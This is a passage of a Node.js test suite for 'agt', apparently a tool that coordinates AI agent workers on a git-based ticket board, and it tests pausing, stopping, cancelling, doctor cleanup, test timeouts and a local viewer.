  assert.notEqual(r.k('pause', '--words', 'lagi').code, 0, 'already paused');
  assert.equal(paused(id2).length, 1);
  assert.equal(paused(id).length, 0, 'its worker is still finishing its step');
  // the foreman's notice to finish is no resume: not recorded
  const hook = (inp) => sh(r.dir, AGT, ['agent', '--hook'], { input: JSON.stringify({ cwd: r.dir, ...inp }) });
  const agentsOf = (t) => fs.readFileSync(path.join(r.dir, '.agent-tickets', 'log', `${t}.jsonl`), 'utf8').trim().split('\n').map(JSON.parse).filter((e) => e.event === 'agent').length;
  const before = agentsOf(id);
  hook({ tool_name: 'SendMessage', tool_input: { to: 'w1', message: `Ticket ${id}. The owner paused the board: finish and end.` } });
  assert.equal(agentsOf(id), before);
  o = r.k('next');
  assert.match(o.out, /^PAUSED since .*"berhenti dulu".*1 ticket\(s\) paused, 1 agent\(s\) still finishing/);
  assert.match(o.out, new RegExp(`WAIT ${id} worker w1`));
  assert.doesNotMatch(o.out, /^(DOD|WORK|REVIEW|START|LAND) /m);
  // the worker ends in its own time: let go, and its ticket is paused from now
  o = stop('w1');
  assert.equal(o.code, 0);
  assert.equal(o.out.trim(), '', 'not told to go on while the board is paused');
  assert.equal(paused(id).length, 1);
  assert.equal(paused(id)[0].agent, 'w1');
  stop('w1');
  assert.equal(paused(id).length, 1, 'once per pause');
  assert.match(r.k('next').out, /2 ticket\(s\) paused, 0 agent\(s\)/);
  // the owner answers a question while paused: the ticket stays paused (review)
  r.k('question', 'new', 'Warna apa?', '--ticket', id2, { role: 'worker', agent: 'w2' });
  r.k('agent', id2, 'worker', 'w2');
  assert.match(r.k('answer', id2, 'Q1', 'biru').out, /after agt resume/);
  assert.match(r.k('next').out, /2 ticket\(s\) paused/);
  assert.notEqual(r.k('pause', '--ended', id).code, 0, 'no agent at work any more');
  // resume: its worker is sent again; the pause ends with that record
  assert.equal(r.k('resume', '--words', 'lanjut').code, 0);
  o = r.k('next');
  assert.match(o.out, new RegExp(`DOD ${id} resume w1`));
  r.k('agent', id, 'worker', 'w1');
  assert.match(r.k('next').out, new RegExp(`WAIT ${id} worker w1`));
  // not paused any more: a worker stopping unhanded is told to go on again
  assert.equal(JSON.parse(stop('w1').out).decision, 'block');
  // an agent that ended before the pause was recorded: the foreman names it
  o = r.k('pause', '--words', 'berhenti lagi', '--ended', id);
  assert.equal(o.code, 0, o.out);
  assert.match(o.out, new RegExp(`PAUSED-NOW .*${id}`));
  assert.doesNotMatch(o.out, /FINISH/);
  assert.equal(paused(id).length, 2);
  assert.doesNotMatch(r.k('next').out, /WAIT/);
});

test('7QX4MB: subagent-stop keeps the last context size of a worker, reviewer or analyst; context --backfill keeps it for recorded agents', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'agt-usage-'));
  sh(dir, 'git', ['init', '-q']);
  fs.mkdirSync(path.join(dir, '.agent-tickets', 'log'), { recursive: true });
  fs.writeFileSync(path.join(dir, '.agent-tickets', 'settings.json'), '{}');
  const claude = path.join(dir, 'claude');
  const sub_ = path.join(claude, 'projects', 'p', 's', 'subagents');
  fs.mkdirSync(sub_, { recursive: true });
  const env = { AGT_CLAUDE_DIR: claude };
  const turn = (id, tokens) => fs.writeFileSync(path.join(sub_, `agent-${id}.jsonl`), `${JSON.stringify({ type: 'assistant', timestamp: '2026-12-17T01:00:00.000Z', message: { model: 'claude-sonnet-5-5', content: [{ type: 'tool_use', name: 'Bash' }], usage: { input_tokens: tokens } } })}\n`);
  const kept = () => fs.readFileSync(path.join(dir, '.agent-tickets', 'context.jsonl'), 'utf8').trim().split('\n').map((l) => JSON.parse(l)).map((r) => [r.agent, r.tokens]);
  const stop = (id, role) => sh(dir, AGT, ['subagent-stop'], { env, input: JSON.stringify({ cwd: dir, agent_type: `agent-tickets:${role}`, agent_id: id }) });
  turn('an1', 1000);
  assert.equal(stop('an1', 'analyst').out, '');
  assert.deepEqual(kept(), [['an1', 1000]]);
  stop('an1', 'analyst');
  assert.deepEqual(kept(), [['an1', 1000]], 'the same reading is not written twice');
  turn('rv1', 2000);
  stop('rv1', 'reviewer');
  turn('an2', 3000);
  fs.writeFileSync(path.join(dir, '.agent-tickets', 'log', 'board.jsonl'), ['an1', 'an2', 'gone1'].map((agent) => JSON.stringify({ event: 'agent', role: 'analyst', agent })).join('\n') + '\n');
  const o = sh(dir, AGT, ['context', '--backfill'], { env });
  assert.match(o.out, /BACKFILLED 1 of 3 agent\(s\).*; 1 without a reading/);
  assert.deepEqual(kept(), [['an1', 1000], ['rv1', 2000], ['an2', 3000]]);
  const { at, ...whole } = JSON.parse(fs.readFileSync(path.join(dir, '.agent-tickets', 'context.jsonl'), 'utf8').split('\n')[1]);
  assert.ok(at > 0);
  assert.deepEqual(whole, { agent: 'rv1', role: 'reviewer', model: 'claude-sonnet-5-5', tokens: 2000, window: 1000000, max: 90000, worked: 0, first: Date.parse('2026-12-17T01:00:00.000Z'), calls: 1 });
  // compacted since its last turn: the size kept before stays
  fs.appendFileSync(path.join(sub_, 'agent-rv1.jsonl'), `${JSON.stringify({ type: 'system', subtype: 'compact_boundary' })}\n`);
  stop('rv1', 'reviewer');
  assert.deepEqual(kept().filter(([a]) => a === 'rv1').at(-1), ['rv1', 2000]);
});

test('subagent-stop: a worker that stops before handing over is told once to end its job', () => {
  const r = repo();
  const id = todo(r);
  const stop = (inp) => {
    const o = sh(r.dir, AGT, ['subagent-stop'], { input: JSON.stringify({ cwd: r.dir, hook_event_name: 'SubagentStop', agent_type: 'agent-tickets:worker', stop_hook_active: false, ...inp }) });
    assert.equal(o.code, 0, o.out);
    return o.out.trim() ? JSON.parse(o.out) : null;
  };
  assert.equal(stop({ agent_id: 'w1' }), null); // not recorded yet
  r.k('agent', id, 'worker', 'w1');
  let d = stop({ agent_id: 'w1' });
  assert.equal(d.decision, 'block');
  assert.match(d.reason, new RegExp(`Ticket ${id} is still yours`));
  assert.match(d.reason, /agt propose .*agt question new .*agt stop/);
  assert.match(d.reason, /NOT-DONE — <reason>/);
  assert.equal(stop({ agent_id: 'w1', stop_hook_active: true }), null);
  assert.equal(stop({ agent_id: 'w2' }), null);
  assert.equal(stop({ agent_id: 'w1', agent_type: 'kerjaan2:worker' }), null);
  // it asked: the board moved, it may stop
  r.k('question', 'new', 'Warna apa?', '--ticket', id, W);
  assert.equal(stop({ agent_id: 'w1' }), null);
  r.k('answer', id, 'Q1', 'biru');
  assert.equal(stop({ agent_id: 'w1' }), null); // not resumed yet
  // work stage: resumed and stopping without submit
  const id2 = todo(r, 'Kedua');
  started(r, id2);
  r.k('agent', id2, 'worker', 'w1');
  d = stop({ agent_id: 'w1' });
  assert.match(d.reason, new RegExp(`Ticket ${id2} .*agt submit ${id2}.*--gap`));
  // no board: nothing, and never a failure
  const plain = tmpdir('agt-plain-');
  assert.equal(sh(plain, AGT, ['subagent-stop'], { input: JSON.stringify({ cwd: plain, agent_id: 'w1', agent_type: 'agent-tickets:worker' }) }).out, '');
  assert.equal(sh(plain, AGT, ['subagent-stop'], { input: 'not json' }).code, 0);
});

test('doctor: stray worktrees, done or orphan branches and stale locks are found, and --fix removes the clean ones', () => {
  const r = repo();
  assert.equal(r.k('doctor').out.trim(), 'OK nothing to clean');
  const id = todo(r);
  const wt = started(r, id);
  assert.equal(r.k('doctor').out.trim(), 'OK nothing to clean'); // in flight
  const wtRoot = path.join(r.dir, '.agent-tickets', 'worktrees');
  // a clean stray worktree on an orphan branch, and a dirty one
  r.git('worktree', 'add', '-q', '-b', 'agt/999999999999', path.join(wtRoot, '999999999999'), 'main');
  r.git('worktree', 'add', '-q', '--detach', path.join(wtRoot, 'old'), 'main');
  fs.writeFileSync(path.join(wtRoot, 'old', 'wip.txt'), 'x');
  // a merged orphan branch, an unmerged one
  r.git('branch', 'agt/888888888888', 'main');
  r.git('branch', 'agt/777777777777', 'main');
  r.git('-C', wt, 'commit', '-q', '--allow-empty', '-m', 'w');
  r.git('branch', '-f', 'agt/777777777777', `agt/${id}`);
  // a stale lock
  const lock = path.join(r.dir, '.agent-tickets', '.land.lock');
  fs.mkdirSync(lock);
  fs.writeFileSync(path.join(lock, 'pid'), '999999');
  let o = r.k('doctor');
  assert.equal(o.code, 1, o.out);
  assert.match(o.out, /^FOUND worktree \S+999999999999 belongs to no ticket in flight \(--fix removes it\)$/m);
  assert.match(o.out, /^FOUND worktree \S+old belongs to no ticket in flight; it holds uncommitted changes, kept$/m);
  assert.match(o.out, /^FOUND branch agt\/888888888888: no ticket 888888888888 exists; main holds it \(--fix removes it\)$/m);
  assert.match(o.out, /^FOUND branch agt\/777777777777: .*kept$/m);
  assert.match(o.out, /^FOUND stale lock \S+\.land\.lock \(process 999999 is gone\)/m);
  assert.doesNotMatch(o.out, new RegExp(`agt/${id}|worktrees/${id}`));
  o = r.k('doctor', '--fix');
  assert.equal(o.code, 0, o.out);
  assert.match(o.out, /^FIXED worktree \S+999999999999/m);
  assert.match(o.out, /^FIXED stale lock/m);
  assert.match(o.out, /^FIXED branch agt\/888888888888/m);
  assert.match(o.out, /^FIXED branch agt\/999999999999/m); // its worktree went first
  assert.ok(!fs.existsSync(path.join(wtRoot, '999999999999')) && fs.existsSync(path.join(wtRoot, 'old', 'wip.txt')) && !fs.existsSync(lock));
  assert.ok(fs.existsSync(wt));
  const left = r.git('branch', '--list', 'agt/*').out;
  assert.match(left, /777777777777/);
  assert.match(left, new RegExp(id));
  assert.doesNotMatch(left, /888888888888|999999999999/);
  // a reviewer may not run it
  assert.match(r.k('doctor', R).out, /REFUSED `agt doctor` is not the reviewer's to run/);
});

// ----- TEST-15, LIFE-T26: stopped tickets -----

const FAST = { AGT_TEST_TIMEOUT_SECONDS: '1' };

test('TEST-15: a timeout is recorded; the second stops the ticket for the owner; retry-same goes on and the count restarts', () => {
  const r = repo({ max_parallel: 1 });
  const id = todo(r);
  const wt = started(r, id);
  r.k('agent', id, 'worker', 'w1');
  commit(wt, 'app.txt', 'one\ntwo\nthree\nfour\n');
  let o = r.k('test', id, '--tests', 'sleep 5', { ...W, env: FAST });
  assert.equal(o.code, 1, o.out);
  assert.match(o.out, /TESTS TIMED OUT: `sleep 5` reached test_timeout_minutes/);
  assert.match(o.out, /recorded on .*a second time stops the ticket/);
  assert.equal(phase(r, id), 'in_progress working');
  const tl = r.k('history', id).out;
  assert.match(tl, /timeout/);
  // the second, at submit: stopped, waits for the owner, uses no room
  r.k('write', id, 'Handoff', 'Baris empat.', W);
  o = r.k('submit', id, '--tests', 'sleep 5', { ...W, env: FAST });
  assert.equal(o.code, 1, o.out);
  assert.match(o.out, /NOT SUBMITTED .*nothing was handed over/);
  assert.match(o.out, new RegExp(`STOPPED ${id}: time 2 .*Report: STOPPED — its tests reached the time limit twice`));
  assert.equal(phase(r, id), 'in_progress owner:stopped');
  assert.match(fs.readFileSync(ticketFile(r, id), 'utf8'), /- Q1 \[stopped\] Stopped: its tests reached the time limit twice/);
  const id2 = todo(r, 'Kedua');
  ready(r, id2);
  let n = r.k('next').out;
  assert.match(n, new RegExp(`OWNER ${id} stopped: stopped \\(its tests reached the time limit twice\\): retry-same \\| retry-new, or amend`));
  assert.doesNotMatch(n, /STUCK/);
  assert.match(n, new RegExp(`START ${id2}`));
  assert.match(r.k('status').out, /ACTIVE 0\/1/);
  assert.match(r.k('questions').out, new RegExp(`^${id}: stopped \\[work stage\\]: its tests reached the time limit twice: agt owner ${id} retry-same\\|retry-new`, 'm'));
  // the worker is not owed to the ticket any more: SubagentStop lets it go
  const so = sh(r.dir, AGT, ['subagent-stop'], { input: JSON.stringify({ cwd: r.dir, agent_type: 'agent-tickets:worker', agent_id: 'w1', stop_hook_active: false }) });
  assert.equal(so.out.trim(), '');
  assert.equal(r.k('owner', id, 'accept', '--words', 'x').code, 1);
  o = r.k('owner', id, 'retry-same', '--words', 'database sudah saya nyalakan');
  assert.equal(o.code, 0, o.out);
  assert.match(o.out, new RegExp(`CONTINUE ${id}: the same worker w1 goes on`));
  assert.match(fs.readFileSync(ticketFile(r, id), 'utf8'), /\[stopped\][^\n]*\n {2}→ owner chose retry-same: "database sudah saya nyalakan"/);
  n = r.k('next').out;
  assert.match(n, new RegExp(`WORK ${id} resume w1 the owner chose retry-same after the ticket stopped`));
  assert.doesNotMatch(n, new RegExp(`START ${id2}`));
  r.k('agent', id, 'worker', 'w1');
  assert.match(r.k('brief', id, '--role', 'worker', W).out, /mode: stopped[\s\S]*Stopped, and the owner decided/);
  // the count restarted: one more timeout is the first again
  o = r.k('test', id, '--tests', 'sleep 5', { ...W, env: FAST });
  assert.match(o.out, /a second time stops the ticket/);
  assert.equal(phase(r, id), 'in_progress working');
  o = r.k('submit', id, '--tests', 'node --test t.test.mjs', W);
  assert.equal(o.code, 0, o.out);
});

test('LIFE-T26: stop --stopped is refused while the ticket already waits for the owner', () => {
  const r = repo();
  const id = todo(r);
  started(r, id);
  r.k('agent', id, 'worker', 'w1');
  r.k('question', 'new', 'refund dua kali?', '--ticket', id, '--gap', 'K7M2QX', W);
  assert.match(r.k('stop', id, '--stopped', 'x').out, /already waits for the owner \(question\)/);
  assert.match(r.k('next').out, new RegExp(`OWNER ${id} question`));
});

test('LIFE-T26: stop --stopped stops a ticket in in_progress; refusals; retry-new asks for a new worker; amend clears it', () => {
  const r = repo();
  const id = todo(r);
  assert.match(r.k('stop', id, '--stopped', 'x').out, /only a ticket in in_progress/);
  started(r, id);
  r.k('agent', id, 'worker', 'w1');
  assert.match(r.k('stop', id, '--stopped', ' ').out, /usage: agt stop/);
  assert.match(r.k('stop', id, '--stopped', 'x', '--split', 'y').out, /usage: agt stop/);
  // the foreman's alone; the worker's own stop is for the DoD stage only
  assert.equal(r.k('stop', id, '--stopped', 'x', W).code, 6);
  assert.equal(r.k('stop', id, '--stopped', 'x', R).code, 6);
  assert.match(r.k('stop', id, '--split', 'x', W).out, /not in its DoD stage/);
  assert.equal(phase(r, id), 'in_progress working');
  let o = r.k('stop', id, '--stopped', 'data pesanan dari backend belum ada');
  assert.equal(o.code, 0, o.out);
  assert.match(o.out, new RegExp(`STOPPED ${id}: its worker stopped \\(data pesanan dari backend belum ada\\)`));
  assert.match(r.k('stop', id, '--stopped', 'lagi').out, /already stopped/);
  assert.equal(phase(r, id), 'in_progress owner:stopped');
  assert.match(fs.readFileSync(ticketFile(r, id), 'utf8'), /- Q1 \[stopped\] Worker w1 stopped: data pesanan dari backend belum ada/);
  assert.match(r.k('next').out, new RegExp(`OWNER ${id} stopped: stopped \\(data pesanan dari backend belum ada\\)`));
  assert.match(r.k('status').out, /ACTIVE 0\//);
  assert.match(r.k('history', id).out, /released/);
  o = r.k('owner', id, 'retry-new', '--words', 'backend sudah masuk, coba lagi');
  assert.match(o.out, /a new worker goes on/);
  assert.match(r.k('next').out, new RegExp(`WORK ${id} new model=sonnet the owner chose retry-new after the ticket stopped`));
  r.k('agent', id, 'worker', 'w2');
  assert.match(r.k('brief', id, '--role', 'worker', { role: 'worker', agent: 'w2' }).out, /mode: stopped/);
  // stopped again, then the owner amends: the stop is cleared
  r.k('stop', id, '--stopped', 'butuh API lain');
  assert.equal(phase(r, id), 'in_progress owner:stopped');
  o = r.k('amend', id, '--words', 'tanpa data backend dulu, pakai data contoh');
  assert.equal(o.code, 0, o.out);
  assert.doesNotMatch(phase(r, id), /owner/);
  assert.doesNotMatch(r.k('next').out, /OWNER/);
});

// ----- cancel (§112, LIFE-T27) -----

test('LIFE-T27: the owner cancels a ticket in todo or in_progress; its words are recorded and the worktree goes', () => {
  const r = repo();
  const a = todo(r, 'A');
  // refusals: subagents, no words, unknown ticket
  assert.equal(r.k('cancel', a, '--words', 'tidak jadi', W).code, 6);
  assert.equal(r.k('cancel', a, '--words', 'tidak jadi', { role: 'analyst' }).code, 6);
  assert.notEqual(r.k('cancel', a).code, 0);
  let o = r.k('cancel', a, '--words', 'tidak jadi, sudah ada di aplikasi lain');
  assert.equal(o.code, 0, o.out);
  assert.match(o.out, new RegExp(`CANCELLED ${a} \\(was in todo\\)`));
  assert.equal(phase(r, a), 'cancel cancel');
  assert.match(fs.readFileSync(ticketFile(r, a), 'utf8'), /Owner cancelled the ticket \(it was in todo\): "tidak jadi, sudah ada di aplikasi lain"/);
  assert.match(r.k('history', a).out, /cancelled words=tidak jadi, sudah ada di aplikasi lain from=todo/);
  assert.match(r.k('history', 'board').out, new RegExp(`cancelled ticket=${a} from=todo`));
  assert.match(r.k('cancel', a, '--words', 'lagi').out, /already cancelled/);
  // ls hides it unless --all or cancel is named; status counts it
  assert.doesNotMatch(r.k('ls').out, new RegExp(a));
  assert.match(r.k('ls', 'cancel').out, new RegExp(`^${a} cancel`, 'm'));
  assert.match(r.k('status').out, /todo:0 in_progress:0 review:0 done:0 cancel:1/);
  // in work: the clean worktree and the branch main holds all of are removed
  const b = todo(r, 'B');
  const wt = started(r, b);
  assert.ok(fs.existsSync(wt));
  o = r.k('cancel', b, '--words', 'batal');
  assert.equal(o.code, 0, o.out);
  assert.match(o.out, /REMOVED-WORKTREE[\s\S]*REMOVED-BRANCH agt\//);
  assert.ok(!fs.existsSync(wt));
  assert.equal(r.git('branch', '--list', `agt/${b}`).out.trim(), '');
  assert.match(r.k('next').out, /^IDLE$/m);
  // a branch with commits main lacks is kept and named
  const c2 = todo(r, 'C');
  commit(started(r, c2), 'app.txt', 'one\nfour\n');
  o = r.k('cancel', c2, '--words', 'batal juga');
  assert.match(o.out, new RegExp(`REMOVED-WORKTREE[\\s\\S]*KEPT-BRANCH agt/${c2}: it holds commits main does not have`));
  assert.notEqual(r.git('branch', '--list', `agt/${c2}`).out.trim(), '');
  assert.equal(r.k('doctor').out.trim(), 'OK nothing to clean');
  // a done ticket is not cancelled
  const d = todo(r, 'D');
  passed(r, d, { opts: { worker: { role: 'worker', agent: 'w2' } } });
  r.k('land');
  o = r.k('cancel', d, '--words', 'batal');
  assert.notEqual(o.code, 0);
  assert.match(o.out, /has landed/);
});

test('LIFE-T27: a cancelled ticket leaves its milestone, room and owner questions; who waits on it stays blocked', () => {
  const r = repo({ max_parallel: 1 });
  const a = todo(r, 'A');
  const b = todo(r, 'B', ['--milestone', 'current', '--blocked-by', a]);
  const ms = r.k('show', a, '--state').out.match(/MILESTONE (MS-\S+)/)[1];
  // a in work holds the one room; b waits for a
  started(r, a);
  assert.match(r.k('show', b, '--state').out, /STATUS todo blocked/);
  assert.doesNotMatch(r.k('next').out, new RegExp(`DOD ${b}`));
  let o = r.k('cancel', a, '--words', 'A tidak diperlukan');
  assert.match(o.out, new RegExp(`WAITING-ON-CANCELLED ${b}: ${a}`));
  // §112: b stays blocked; agt next asks for the analyst to re-examine it
  assert.match(r.k('show', b, '--state').out, new RegExp(`STATUS todo blocked[\\s\\S]*waiting: ${a}`));
  o = r.k('next').out;
  assert.doesNotMatch(o, new RegExp(`DOD ${b}`));
  assert.match(o, new RegExp(`REEXAMINE ${b}: its blocker ${a} was cancelled \\("A tidak diperlukan"\\); brief the analyst .*--job reexamine`));
  // the analyst's brief for the job names the blocker and the owner's words
  o = r.k('brief', b, '--role', 'analyst', '--job', 'reexamine', { role: 'analyst' });
  assert.equal(o.code, 0);
  assert.match(o.out, /Re-examine a ticket whose blocker was cancelled/);
  assert.match(o.out, new RegExp(`Cancelled blocker — ${a}: the owner said "A tidak diperlukan"`));
  assert.match(o.out, /PROPOSE-CANCEL/);
  assert.equal(r.k('brief', a, '--role', 'analyst', '--job', 'reexamine', { role: 'analyst' }).code, 6);
  // dropping the dependency ends the line; b's DoD stage goes on in the room a freed
  r.k('set', b, 'blocked_by=', { role: 'analyst' });
  o = r.k('next').out;
  assert.doesNotMatch(o, /REEXAMINE/);
  assert.match(o, new RegExp(`DOD ${b}`));
  r.k('agent', b, 'worker', 'w1');
  r.k('question', 'new', 'Warna tombol?', '--ticket', b, W);
  assert.match(r.k('questions').out, /Warna tombol/);
  o = r.k('cancel', b, '--words', 'B juga tidak');
  assert.match(o.out, /CANCELLED/);
  assert.doesNotMatch(r.k('next').out, new RegExp(b));
  assert.equal(r.k('questions').out.trim(), 'NONE');
  assert.match(r.k('status').out, new RegExp(`MILESTONE ${ms} .*cancel:2`));
  assert.doesNotMatch(r.k('status').out, /reached/);
  // a milestone whose remaining tickets are all done is reached
  const c2 = todo(r, 'C', ['--milestone', ms]);
  const d = todo(r, 'D', ['--milestone', ms]);
  passed(r, c2, { opts: { worker: { role: 'worker', agent: 'w2' } } });
  o = r.k('land');
  assert.doesNotMatch(o.out, /MILESTONE-REACHED/);
  // a waiting ticket the owner cancels too leaves no REEXAMINE line
  const e = todo(r, 'E', ['--milestone', ms, '--blocked-by', d]);
  o = r.k('cancel', d, '--words', 'D tidak jadi');
  assert.match(o.out, new RegExp(`WAITING-ON-CANCELLED ${e}`));
  assert.match(r.k('next').out, new RegExp(`REEXAMINE ${e}: its blocker ${d}`));
  assert.doesNotMatch(o.out, new RegExp(`REACHED ${ms}`));
  o = r.k('cancel', e, '--words', 'E ikut batal');
  assert.match(o.out, new RegExp(`REACHED ${ms}`));
  assert.doesNotMatch(r.k('next').out, /REEXAMINE/);
  assert.match(r.k('status').out, new RegExp(`MILESTONE ${ms} reached`));
  assert.match(r.k('next').out, new RegExp(`FULLTESTS ${ms}`));
  r.k('fulltest', ms);
  assert.match(r.k('milestone', 'pass', ms, '--words', 'lolos').out, /GATE-PASSED/);
});

test('AGT-51, AGT-F21: what the owner must decide is a question on the ticket; next neither repeats REEXAMINE nor loses the ticket', () => {
  const r = repo({ max_parallel: 4 });
  const a = todo(r, 'A');
  const b = todo(r, 'B');
  ready(r, b);
  r.k('set', b, `blocked_by=${a}`);
  const c = todo(r, 'C', ['--blocked-by', a]);
  const d = todo(r, 'D', ['--blocked-by', a]);
  const e = r.k('new', 'E', '--background', 'x', '--blocked-by', a, { role: 'analyst' }).out.match(/CREATED (\d+)/)[1];
  // the worker's own question, asked before the cancel, does not stand for it
  r.k('question', 'new', 'Warna?', '--ticket', d, W);
  r.k('cancel', a, '--words', 'A tidak jadi');
  let o = r.k('next').out;
  for (const id of [b, c, d, e]) assert.match(o, new RegExp(`REEXAMINE ${id}: its blocker ${a} .*brief the analyst`));
  // asked wherever the ticket stands (ready, DoD stage, backlog): OWNER replaces REEXAMINE
  const ask = (id) => r.k('question', 'new', `Ubah ${id}?`, '--ticket', id).out.match(/question (\w{6})/)[1];
  const [qb, qc, qe] = [ask(b), ask(c), ask(e)];
  o = r.k('next').out;
  for (const [id, q] of [[b, qb], [c, qc], [e, qe]]) {
    assert.match(o, new RegExp(`OWNER ${id} question: .*question ${q}`));
    assert.doesNotMatch(o, new RegExp(`(REEXAMINE|START|DOD) ${id}`));
  }
  assert.match(o, new RegExp(`REEXAMINE ${d}`));
  assert.match(r.k('questions').out, /HOLDS WORK 4/);
  // answered: the ticket stays blocked and next says what is left to record
  o = r.k('answer', qb, 'pakai sumber data B saja').out;
  assert.match(o, new RegExp(`now record it: agt amend ${b}`));
  o = r.k('next').out;
  assert.match(o, new RegExp(`REEXAMINE ${b}: .*the owner answered question ${qb} \\("pakai sumber data B saja"\\); record it: agt amend ${b}`));
  assert.doesNotMatch(o, new RegExp(`(START|OWNER) ${b}`));
  // amended: the analyst looks again; dropping the blocker ends it
  assert.equal(r.k('amend', b, '--words', 'pakai sumber data B saja').code, 0);
  assert.match(r.k('next').out, new RegExp(`REEXAMINE ${b}: .*brief the analyst`));
  r.k('set', b, 'blocked_by=');
  // the owner keeps c
  r.k('answer', qc, 'tetap');
  r.k('set', c, 'blocked_by=');
  // the owner cancels e: no answer needed, its question goes with it
  r.k('cancel', e, '--words', 'E ikut batal');
  o = r.k('next').out;
  assert.match(o, new RegExp(`DOD ${b}`));
  assert.match(o, new RegExp(`DOD ${c}`));
  assert.doesNotMatch(o, new RegExp(`(REEXAMINE|OWNER) (${b}|${c}|${e})`));
  assert.doesNotMatch(r.k('questions').out, new RegExp(`${qb}|${qc}|${qe}`));
  // an older log's reexamined event is read without harm: the ticket is re-examined again
  fs.appendFileSync(path.join(r.dir, '.agent-tickets', 'log', `${d}.jsonl`), `${JSON.stringify({ t: new Date().toISOString(), event: 'reexamined', result: 'cancel', why: 'x', by: 'analyst' })}\n`);
  assert.match(r.k('next').out, new RegExp(`REEXAMINE ${d}`));
  assert.match(r.k('history', d).out, /reexamined/);
});

test('OPEN-19: Review entries carry their local date and time (YYYY-MM-DD HH:MM)', () => {
  const r = repo();
  const id = todo(r);
  passed(r, id);
  const review = fs.readFileSync(ticketFile(r, id), 'utf8').split(/^## Review$/m)[1].split(/^## /m)[0];
  const entries = review.split('\n').filter((l) => l.startsWith('- '));
  assert.equal(entries.length, 2, review);
  assert.match(entries[0], /^- \d{4}-\d{2}-\d{2} \d{2}:\d{2} DoD agreed$/);
  assert.match(entries[1], /^- \d{4}-\d{2}-\d{2} \d{2}:\d{2} Round 1 at \w{7}: passed$/);
});

// ----- the "tests running" marker (F28) and the viewer's auto-start (F91) -----

test('F28: a test run leaves runs/<name>.running while it runs (ticket or milestone, kind, command, pid, who, when) and removes it after, also after a timeout; a marker of a dead agt is ignored', async () => {
  const r = repo();
  const id = todo(r);
  started(r, id);
  const out = tmpdir('agt-mark-');
  const runs = path.join(r.dir, '.agent-tickets', 'runs');
  const grab = (to) => `cat "$AGT_MAIN_TREE"/.agent-tickets/runs/*.running > ${to}`;
  let o = r.k('test', id, '--', grab(path.join(out, 'own.json')), W);
  assert.equal(o.code, 0, o.out);
  const m = JSON.parse(fs.readFileSync(path.join(out, 'own.json'), 'utf8'));
  assert.equal(m.ticket, id);
  assert.equal(m.kind, 'test');
  assert.equal(m.part, 'own');
  assert.equal(m.command, grab(path.join(out, 'own.json')));
  assert.equal(m.by, 'worker:w1');
  assert.ok(Number.isInteger(m.pid) && m.pid > 0);
  assert.ok(Math.abs(Date.now() - m.started) < 60000);
  assert.match(m.log, new RegExp(`runs/${id}-test-own\\.log$`));
  const marks = () => fs.readdirSync(runs).filter((n) => n.endsWith('.running'));
  assert.deepEqual(marks(), []);
  // full tests: the milestone's run
  const f = path.join(r.dir, '.agent-tickets', 'settings.json');
  fs.writeFileSync(f, JSON.stringify({ ...JSON.parse(fs.readFileSync(f, 'utf8')), full_test_command: grab(path.join(out, 'full.json')) }, null, 2));
  o = r.k('fulltest', 'MS-1');
  assert.equal(o.code, 0, o.out);
  const fm = JSON.parse(fs.readFileSync(path.join(out, 'full.json'), 'utf8'));
  assert.deepEqual([fm.kind, fm.milestone, fm.by], ['fulltest', 'MS-1', 'foreman']);
  assert.deepEqual(marks(), []);
  // a run stopped at the time limit takes its marker away too
  o = r.k('test', id, '--', 'sleep 5', { ...W, env: { AGT_TEST_TIMEOUT_SECONDS: '1' } });
  assert.match(o.out, /TIMED OUT/);
  assert.deepEqual(marks(), []);
  // readers: a marker whose agt is gone is stale
  const { runningTests } = await import('../core/testrun.mjs');
  const dead = spawnSync('true').pid;
  fs.writeFileSync(path.join(runs, 'a.running'), JSON.stringify({ ticket: id, pid: dead, started: 1 }));
  fs.writeFileSync(path.join(runs, 'b.running'), JSON.stringify({ ticket: id, pid: process.pid, started: 2 }));
  fs.writeFileSync(path.join(runs, 'c.running'), '{ half');
  assert.deepEqual(runningTests(runs).map((x) => x.name), ['b']);
  assert.deepEqual(runningTests(path.join(out, 'none')), []);
});

const freePort = () => new Promise((resolve) => {
  const s = net.createServer().listen(0, '127.0.0.1', () => {
    const { port } = s.address();
    s.close(() => resolve(port));
  });
});
const answer = (port, p, timeout = 500) => new Promise((resolve) => {
  const req = http.get({ host: '127.0.0.1', port, path: p, timeout }, (res) => {
    let b = '';
    res.on('data', (c) => { b += c; });
    res.on('end', () => { try { resolve(JSON.parse(b)); } catch { resolve(null); } });
  });
  req.on('timeout', () => req.destroy());
  req.on('error', () => resolve(null));
});
const shAsync = (cwd, args, { input, env = {} } = {}) => new Promise((resolve) => {
  const e = { ...process.env, AGT_CLAUDE_DIR: CLAUDE, ...env };
  for (const k of ['AGT_ROLE', 'AGT_AGENT', 'NODE_TEST_CONTEXT']) delete e[k];
  const c = spawn(AGT, args, { cwd, env: e });
  let out = '';
  c.stdout.on('data', (d) => { out += d; });
  c.stderr.on('data', (d) => { out += d; });
  c.on('close', (code) => resolve({ code, out }));
  c.stdin.end(input || '');
});

test('F91: session-start starts the viewer in the background when work is in flight, reuses one already answering, and starts none when the port holds something else', async () => {
  const r = repo();
  const id = todo(r);
  r.k('agent', id, 'worker', 'w1');
  const port = await freePort();
  const ss = async (p = port) => {
    const o = await shAsync(r.dir, ['session-start'], { input: JSON.stringify({ cwd: r.dir }), env: { AGT_VIEWER_PORT: String(p) } });
    assert.equal(o.code, 0, o.out);
    return { ctx: JSON.parse(o.out).hookSpecificOutput.additionalContext };
  };
  let pid = null;
  try {
    let h = await ss();
    assert.match(h.ctx, new RegExp(`^Viewer: http://127\\.0\\.0\\.1:${port}/ \\(read-only, started in the background`, 'm'));
    assert.match(h.ctx, new RegExp(`WAIT ${id} worker w1`));
    let v = null;
    for (let i = 0; i < 50 && !v; i++) {
      await new Promise((res) => setTimeout(res, 100));
      v = await answer(port, '/api/viewer');
    }
    assert.equal(v?.viewer, 'agent-tickets', 'the viewer answers');
    pid = v.pid;
    assert.equal(v.root, path.dirname(r.dir), 'it shows the folder the repo sits in');
    assert.ok((await answer(port, '/api/boards', 15000))?.boards.some((b) => b.name === path.basename(r.dir)));
    h = await ss();
    assert.match(h.ctx, new RegExp(`^Viewer: http://127\\.0\\.0\\.1:${port}/ \\(read-only, already running`, 'm'));
    assert.equal((await answer(port, '/api/viewer')).pid, pid, 'the same viewer, none started beside it');
    // something else on a port: no viewer is started there
    const other = http.createServer((q, s) => s.end('hello')).listen(0, '127.0.0.1');
    await new Promise((res) => other.once('listening', res));
